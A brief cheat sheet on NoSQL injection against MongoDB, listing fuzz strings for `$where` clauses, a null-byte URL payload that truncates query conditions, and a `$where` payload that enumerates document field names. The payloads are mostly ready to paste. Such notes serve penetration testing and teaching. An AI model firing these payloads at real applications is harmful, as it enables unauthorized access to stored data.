# NoSQL Injection (NoSQLi)

Fuzz strings to check if any possible NoSQLi in `$where`:

```
'"`{
;$Foo}
$Foo \xYZ
```

Add a null character after the category value. MongoDB may ignore all characters after a null character. This means that any additional conditions on the MongoDB query are ignored:

```
https://insecure-website.com/product/lookup?category=fizzy'%00

results in: this.category == 'fizzy'\u0000' && this.released == 1

' && this.released == 1 are ignored
```

When operator injection is available, it's possible to enumerate an object field name by injection the following payload:

```
"$where":"Object.keys(this)[0].match('^.{0}a.*')"
```

**Note**: field at position 0 should generally be `_id`